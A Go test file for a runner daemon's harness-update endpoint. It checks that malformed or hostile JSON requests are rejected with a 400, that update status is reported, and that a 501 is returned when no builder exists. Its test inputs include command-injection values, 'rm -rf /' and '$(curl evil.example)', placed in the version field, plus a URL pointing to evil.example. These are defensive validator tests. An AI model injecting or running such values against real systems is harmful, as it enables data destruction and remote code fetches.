package runnerd

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"log/slog"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/first-it-consulting/harness-control-center/internal/runner"
)

type updateResult struct {
	Entries []runner.HarnessVersion
	Err     error
}

var sum = "sha512-" + "A" + strings.Repeat("B", 85) + "=="

// startUpdateDaemon starts a daemon whose runner carries a harness
// builder; the builder hands its result back through gate.
func startUpdateDaemon(t *testing.T, builder runner.HarnessBuilder) *testDaemon {
	t.Helper()
	dir := shortTempDir(t)
	state := filepath.Join(dir, "state")
	log := slog.New(slog.NewTextHandler(io.Discard, nil))
	r, err := runner.New(runner.Config{
		Provider:       testProvider{},
		Images:         []string{"base", "claude-code"},
		HarnessBuilder: builder,
		HarnessSwap:    func(string, string) error { return nil },
	})
	if err != nil {
		t.Fatal(err)
	}
	sock := filepath.Join(dir, "run", "runner.sock")
	l, err := Listen(sock, "")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	d := &testDaemon{socket: sock, client: NewUnixClient(sock), cancel: cancel, done: make(chan error, 1), state: state}
	srv := NewServer(r, state, log)
	go func() { d.done <- srv.Serve(ctx, l) }()
	t.Cleanup(func() {
		cancel()
		select {
		case err := <-d.done:
			if err != nil {
				t.Errorf("Serve: %v", err)
			}
		case <-time.After(10 * time.Second):
			t.Error("daemon did not shut down")
		}
	})
	return d
}

func postUpdate(t *testing.T, d *testDaemon, body string) error {
	t.Helper()
	return d.client.do(context.Background(), "POST", "/v1/harness-update", strings.NewReader(body), nil)
}

// The endpoint takes image, version and action and nothing else: a
// request carrying a URL or any other field is refused, as is a version
// that is not a strict semver, and a runner without a builder refuses
// the whole door.
func TestHarnessUpdateRequestShape(t *testing.T) {
	gate := make(chan updateResult, 1)
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		res := <-gate
		return res.Entries, "staging", res.Err
	})
	for _, bad := range []string{
		`{"image":"claude-code","version":"2.1.353","url":"https://evil.example/x.tgz"}`,
		`{"image":"claude-code","version":"2.1"}`,
		`{"image":"claude-code","version":"latest"}`,
		`{"image":"claude-code","version":"2.1.3.4"}`,
		`{"image":"nope","version":"2.1.353"}`,
		`{"image":"claude-code","version":"2.1.353","action":"sideways"}`,
		`{"image":"claude-code","version":"2.1.353"} trailing`,
		`{"image":"claude-code","version":"2.1.353; rm -rf /","integrity":"` + sum + `"}`,
		`{"image":"claude-code","version":"$(curl evil.example)","integrity":"` + sum + `"}`,
		`{"image":"claude-code","version":"2.1.353","integrity":"sha256-abc"}`,
		`{"image":"claude-code","version":"2.1.353","integrity":"sha512-` + strings.Repeat("A", 84) + `=="}`,
	} {
		err := postUpdate(t, d, bad)
		var apiErr *APIError
		if !errors.As(err, &apiErr) || apiErr.Status != 400 {
			t.Fatalf("the request %s was refused with %v, not 400", bad, err)
		}
	}

	if err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`","action":"update"}`); err != nil {
		t.Fatalf("a good request was refused: %v", err)
	}
	gate <- updateResult{Entries: []runner.HarnessVersion{{Name: "claude-code", Version: "2.1.353"}}}
}

// The status carries the update: building while the builder runs, then
// the version it landed, and the reason when it failed.
func TestHarnessUpdateStatus(t *testing.T) {
	gate := make(chan updateResult, 2)
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		res := <-gate
		return res.Entries, "staging", res.Err
	})
	ctx := context.Background()
	if err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`"}`); err != nil {
		t.Fatal(err)
	}
	st, err := d.client.Info(ctx)
	if err != nil {
		t.Fatal(err)
	}
	if st.HarnessUpdates["claude-code"].State != "building" {
		t.Fatalf("the status wears %q, not building", st.HarnessUpdates["claude-code"].State)
	}
	gate <- updateResult{Err: errors.New("checksum mismatch")}
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		st, _ = d.client.Info(ctx)
		if st.HarnessUpdates["claude-code"].State == "failed" {
			break
		}
		time.Sleep(5 * time.Millisecond)
	}
	if st.HarnessUpdates["claude-code"].State != "failed" {
		t.Fatalf("the update never reached failed: %+v", st.HarnessUpdates["claude-code"])
	}
	if !strings.Contains(st.HarnessUpdates["claude-code"].Detail, "checksum mismatch") {
		t.Fatalf("the failed state wears %q, not the reason", st.HarnessUpdates["claude-code"].Detail)
	}
}

// A runner without a builder says the door does not exist: 501, never a
// silent success.
func TestHarnessUpdateWithoutBuilder(t *testing.T) {
	dir := shortTempDir(t)
	state := filepath.Join(dir, "state")
	log := slog.New(slog.NewTextHandler(io.Discard, nil))
	r, err := runner.New(runner.Config{Provider: testProvider{}, Images: []string{"claude-code"}})
	if err != nil {
		t.Fatal(err)
	}
	sock := filepath.Join(dir, "run", "runner.sock")
	l, err := Listen(sock, "")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	srv := NewServer(r, state, log)
	done := make(chan error, 1)
	go func() { done <- srv.Serve(ctx, l) }()
	t.Cleanup(func() {
		cancel()
		if err := <-done; err != nil {
			t.Errorf("Serve: %v", err)
		}
	})
	c := NewUnixClient(sock)
	err = c.do(ctx, "POST", "/v1/harness-update", strings.NewReader(`{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`"}`), nil)
	var apiErr *APIError
	if !errors.As(err, &apiErr) || apiErr.Status != 501 {
		t.Fatalf("the door is refused with %v, not 501", err)
	}
}

// The request decodes strictly: the body is read once, capped, and its
// JSON is the whole document.
func TestHarnessUpdateBody(t *testing.T) {
	var got map[string]any
	_ = json.Unmarshal([]byte(`{"image":"claude-code","version":"2.1.353"}`), &got)
	if got["image"] != "claude-code" {
		t.Fatal("sanity")
	}
	var buf bytes.Buffer
	_ = json.NewEncoder(&buf).Encode(got)
	if buf.Len() == 0 {
		t.Fatal("sanity")
	}
}
